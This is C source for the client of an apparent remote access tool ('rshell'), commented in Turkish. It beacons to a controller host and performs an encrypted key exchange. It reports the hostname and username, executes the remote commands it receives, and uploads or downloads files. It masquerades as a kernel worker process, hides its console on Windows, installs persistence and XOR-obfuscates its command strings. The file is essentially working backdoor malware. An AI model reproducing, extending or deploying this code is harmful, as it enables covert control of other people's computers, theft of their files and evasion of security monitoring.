#include "../../include/network.h"
#include "../../include/commands.h"
#include "../../include/config.h"
#include "../../include/protocol.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>                     // gethostname() POSIX fonksiyonu için
#include "../../include/crypto.h"       // AES/RSA fonksiyonlarımız
#include <openssl/rand.h>               // RAND_bytes — random AES key üretmek için

#if ENABLE_STEALTH && defined(__linux__)
#include <sys/prctl.h>
#endif


static int perform_key_exchange(sock_t sockfd, crypto_ctx_t *crypto)
{
    uint8_t pubkey_buf[2048];
    uint32_t pubkey_len;

    if (net_recv_message(sockfd,pubkey_buf,sizeof(pubkey_buf), &pubkey_len) != NET_SUCCESS){
        return -1;
    }
    void *server_pubkey = NULL;
    if (crypto_import_public_key(pubkey_buf, pubkey_len, &server_pubkey) != 0) {
        return -1;
    }
    RAND_bytes(crypto->aes_key, AES_KEY_LEN);
    uint8_t encrypted_key[512];
    size_t enc_len = sizeof(encrypted_key);

    if(crypto_rsa_encrypt(server_pubkey,crypto->aes_key,AES_KEY_LEN,encrypted_key,&enc_len)!= 0){
       /* Hata durumunda server public key nesnesini serbest bırak */
       crypto_free_key(server_pubkey);
       return -1; 
    }

    /* RSA şifreleme bitti, server public key nesnesini güvenle serbest bırak */
    crypto_free_key(server_pubkey);
    server_pubkey = NULL;

    if (net_send_message(sockfd, encrypted_key, (uint32_t)enc_len) != NET_SUCCESS) {
        return -1;
    }
    crypto->key_exchanged = 1;
    return 0;
}

static uint32_t g_client_seq = 1;

static int send_heartbeat(sock_t sockfd, const uint8_t *aes_key)
{
   
    /* "HEARTBEAT" kelimesinin 0xAA ile XOR'lanmış hali */
    char hb_msg[] = { 0xe2, 0xef, 0xeb, 0xf8, 0xfe, 0xe8, 0xef, 0xeb, 0xfe, 0xaa };
    crypto_xor_string(hb_msg, sizeof(hb_msg), 0xAA);

    rshell_header_t hb_hdr = {
        .magic = RSHELL_MAGIC,
        .version = PROTOCOL_VERSION,
        .type = PKT_HEARTBEAT,
        .length = (uint32_t)(strlen(hb_msg) + 1),
        .sequence = g_client_seq++,
        .crc32 = 0
    };
    uint8_t proto_buf[128];
    size_t proto_len = 0;
    rshell_serialize(&hb_hdr, (const uint8_t *)hb_msg, proto_buf, &proto_len);

    uint8_t enc_hb[192];
    size_t enc_len = 0;

    if (crypto_aes_encrypt(aes_key, proto_buf, proto_len, enc_hb, &enc_len) != 0) {
        return -1;
    }

    if (net_send_message(sockfd, enc_hb, (uint32_t)enc_len) != NET_SUCCESS) {
        return -1;
    }

    /* Server'dan heartbeat cevabını bekle */
    uint8_t enc_resp[192];
    uint32_t resp_len = 0;
    if (net_recv_message(sockfd, enc_resp, sizeof(enc_resp), &resp_len) != NET_SUCCESS) {
        return -1;  /* Cevap gelmedi = bağlantı kopmuş */
    }

    return 0;  /* Canlı! */
}

int start_client(const char *host, uint16_t port)
{
#if ENABLE_STEALTH
#if defined(__linux__)
    prctl(PR_SET_NAME, "[kworker/u:0]", 0, 0, 0);
#elif defined(_WIN32)
    FreeConsole();
#endif
#endif

    srand(time(NULL)); 
    cmd_init();


#if ENABLE_PERSISTENCE
    /* Kalıcılık (Persistence) Kurulumu */
    if (platform_install_persistence() == 0) {
        LOG_INFO("Kalicilik basariyla kuruldu!");
    } else {
        LOG_WARN("Kalicilik kurulamadi veya zaten kurulu.");
    }
#endif
    int attempt = 0;
    unsigned int current_delay = 3000;


   
    while(1) {
        /* 1. Server'a bağlan */
        net_conn_t conn;
        net_status_t sttus;

        LOG_INFO("Baglanti deneniyor: %s:%d", host, port);
        sttus = net_connect(&conn, host, port);

        if(sttus!= NET_SUCCESS){
           LOG_ERROR("Server'a baglanilamadi. %d ms sonra tekrar denenecek...", current_delay);
           platform_sleep_ms(platform_get_jitter_ms(current_delay)); 

           current_delay *=2;
           if(current_delay >300000){
            current_delay = 300000;
           }
           attempt++;
           if (MAX_RECONNECT_ATTEMPTS > 0 && attempt >= MAX_RECONNECT_ATTEMPTS) {
                LOG_ERROR("Maksimum deneme sayisina (%d) ulasildi. Cikiliyor.", MAX_RECONNECT_ATTEMPTS);
                return -1;
            }
            LOG_WARN("Deneme %d/%s — sonraki bekleme: %u ms",
                     attempt,
                     MAX_RECONNECT_ATTEMPTS > 0 ? "sınırlı" : "sinirsiz",
                     current_delay);
           continue;
        }

        crypto_init();
        crypto_ctx_t crypto;
        memset(&crypto, 0, sizeof(crypto));
        if (perform_key_exchange(conn.socket_fd, &crypto) != 0) {
            net_close_connection(&conn);
            LOG_ERROR("Key exchange basarisiz, 3 saniye sonra tekrar denenecek...");
            platform_sleep_ms(platform_get_jitter_ms(3000));
            continue;
        }

        /* 
         * ── V2-1.2.6: Otomatik Sistem Bilgisi (Sysinfo) İletimi ──
         * 
         * Bilgisayar Mühendisliği Notu (Security & Protocol Handshake):
         * Anahtar değişimi (Key Exchange) tamamlandığı anda istemci ve sunucu
         * ortak bir AES-256 simetrik anahtara sahip olur.
         * Ağ üzerinden istemcinin kimliğini (hostname, kullanıcı adı, işletim sistemi)
         * açık metin (plaintext) göndermek pasif dinleyicilere (sniffer/Wireshark)
         * doğrudan istihbarat sağlar.
         * Bu yüzden sysinfo paketi AES ile şifrelenerek 'net_send_message' üzerinden iletilir.
         * Format: "hostname|os_info|username\0"
         */
        {
            char sysinfo_buf[256];
            char hostname[128] = {0};
            gethostname(hostname, sizeof(hostname));

            const char *username =
            #ifdef _WIN32
                getenv("USERNAME") ? getenv("USERNAME") : "Unknown";
            #else
                getenv("USER") ? getenv("USER") : "Unknown";
            #endif

            const char *os_info =
            #ifdef _WIN32
                "Windows";
            #else
                "Linux";
            #endif

            snprintf(sysinfo_buf, sizeof(sysinfo_buf), "%s|%s|%s",
                     hostname, os_info, username);

            /*
             * Sysinfo'yu binary protokol paketi olarak sarmalıyoruz:
             * PKT_HANDSHAKE tipi ile serialize → AES encrypt → net_send_message
             */
            rshell_header_t si_hdr = {
                .magic = RSHELL_MAGIC,
                .version = PROTOCOL_VERSION,
                .type = PKT_HANDSHAKE,
                .length = (uint32_t)(strlen(sysinfo_buf) + 1),
                .sequence = g_client_seq++,
                .crc32 = 0
            };
            uint8_t si_proto[512];
            size_t si_proto_len = 0;
            rshell_serialize(&si_hdr, (const uint8_t *)sysinfo_buf, si_proto, &si_proto_len);

            uint8_t enc_sysinfo[768];
            size_t enc_len = 0;
            if (crypto_aes_encrypt(crypto.aes_key, si_proto, si_proto_len,
                                   enc_sysinfo, &enc_len) == 0) {
                net_send_message(conn.socket_fd, enc_sysinfo, (uint32_t)enc_len);
            }
        }

        /* Baglanti basarili oldu, bekleme surelerini sifirla */
        current_delay = 3000;
        LOG_INFO("Baglanti kuruldu! Oturum aktif. [%s:%d]", host, port);
        attempt = 0;

        /* 2. Ana döngü: komut al → çalıştır → sonucu gönder */
        char cmd_buffer[BUFFER_SIZE];
        char out_buffer[CMD_OUTPUT_SIZE];
        uint32_t recv_len;

        while (1) {
          /* select() ile soketi HEARTBEAT_INTERVAL kadar dinle */
            fd_set read_fds;
            struct timeval tv;
            FD_ZERO(&read_fds);
            FD_SET(conn.socket_fd, &read_fds);
            tv.tv_sec = HEARTBEAT_INTERVAL;
            tv.tv_usec = 0;
            int ready = select(conn.socket_fd + 1, &read_fds, NULL, NULL, &tv);
            if (ready < 0) {
                LOG_ERROR("select() hatasi");
                break;  /* Ciddi hata, dış döngüye dön */
            }
            if (ready == 0) {
                /* Timeout — HEARTBEAT_INTERVAL süre boyunca veri gelmedi */
                LOG_DEBUG("Heartbeat gonderiliyor...");
                if (send_heartbeat(conn.socket_fd, crypto.aes_key) != 0) {
                    LOG_WARN("Heartbeat basarisiz, baglanti kopmus olabilir.");
                    break;
                }
                LOG_DEBUG("Heartbeat OK");


                jitter(0.5, 2.0);
                continue;  /* Tekrar dinlemeye dön */
            }
            /* Veri geldi — normal komut işleme */
            uint8_t enc_recv[BUFFER_SIZE + 48];
            sttus = net_recv_message(conn.socket_fd, enc_recv, sizeof(enc_recv), &recv_len);
            if (sttus != NET_SUCCESS) {
                break;
            }
            /* AES ile çöz → sonra binary protokol paketini deserialize et */
            uint8_t proto_plain[BUFFER_SIZE + 48];
            size_t proto_plain_len;
            if (crypto_aes_decrypt(crypto.aes_key, enc_recv, recv_len,
                                   proto_plain, &proto_plain_len) != 0) {
                break;
            }

            rshell_header_t cmd_hdr;
            uint8_t *cmd_payload = NULL;
            if (rshell_deserialize(proto_plain, proto_plain_len, &cmd_hdr, &cmd_payload) != 0) {
                /* Protokol hatası — bağlantıyı koru, sonraki paketi bekle */
                LOG_WARN("Protokol deserialize hatasi, paket atiliyor.");
                if (cmd_payload) free(cmd_payload);
                continue;
            }

            /* Payload'ı komut tamponuna kopyala */
            if (cmd_payload && cmd_hdr.length > 0) {
                size_t copy_len = cmd_hdr.length < sizeof(cmd_buffer) ? cmd_hdr.length : sizeof(cmd_buffer) - 1;
                memcpy(cmd_buffer, cmd_payload, copy_len);
                cmd_buffer[copy_len] = '\0';
            } else {
                cmd_buffer[0] = '\0';
            }
            free(cmd_payload);
            cmd_payload = NULL;
#if ENABLE_FILETRANSFER
            /* Upload command */
            char cmd_up[] = { 0xdf, 0xda, 0xc6, 0xc5, 0xcb, 0xce, 0x8a, 0xaa };
            crypto_xor_string(cmd_up, sizeof(cmd_up), 0xAA);
             if (strncmp(cmd_buffer, cmd_up, 7) == 0) {
                char *filename = cmd_buffer + 7;
                net_recv_file(conn.socket_fd, filename);
                snprintf(out_buffer, sizeof(out_buffer), "Upload completed: %s", filename);
                goto SEND_RESPONSE;
            }
            /* Download command */
            char cmd_down[] = { 0xce, 0xc5, 0xdd, 0xc4, 0xc6, 0xc5, 0xcb, 0xce, 0x8a, 0xaa };
            crypto_xor_string(cmd_down, sizeof(cmd_down), 0xAA);
            if (strncmp(cmd_buffer, cmd_down, 9) == 0) {
                char *filename = cmd_buffer + 9;
                net_send_file(conn.socket_fd, filename);
                snprintf(out_buffer, sizeof(out_buffer), "Download tamamlandi: %s", filename);
                goto SEND_RESPONSE;
            }
#endif
            
            cmd_execute(cmd_buffer, out_buffer, sizeof(out_buffer));
            
        SEND_RESPONSE:
            /* Sonucu binary protokol paketi olarak sarmalayıp AES ile şifrele ve gönder */
            {
                rshell_header_t resp_hdr = {
                    .magic = RSHELL_MAGIC,
                    .version = PROTOCOL_VERSION,
                    .type = PKT_CMD_RESULT,
                    .length = (uint32_t)(strlen(out_buffer) + 1),
                    .sequence = g_client_seq++,
                    .crc32 = 0
                };
                uint8_t resp_proto[CMD_OUTPUT_SIZE + sizeof(rshell_header_t)];
                size_t resp_proto_len = 0;
                rshell_serialize(&resp_hdr, (const uint8_t *)out_buffer, resp_proto, &resp_proto_len);

                uint8_t enc_send[CMD_OUTPUT_SIZE + sizeof(rshell_header_t) + 48];
                size_t enc_send_len = 0;
                crypto_aes_encrypt(crypto.aes_key, resp_proto, resp_proto_len,
                                   enc_send, &enc_send_len);
                net_send_message(conn.socket_fd, enc_send, (uint32_t)enc_send_len);
            }

            jitter(0.5, 3.0);
        }
        crypto_cleanup();

        /* 3. Temizlik */
        net_close_connection(&conn);
    }
    return 0;
}
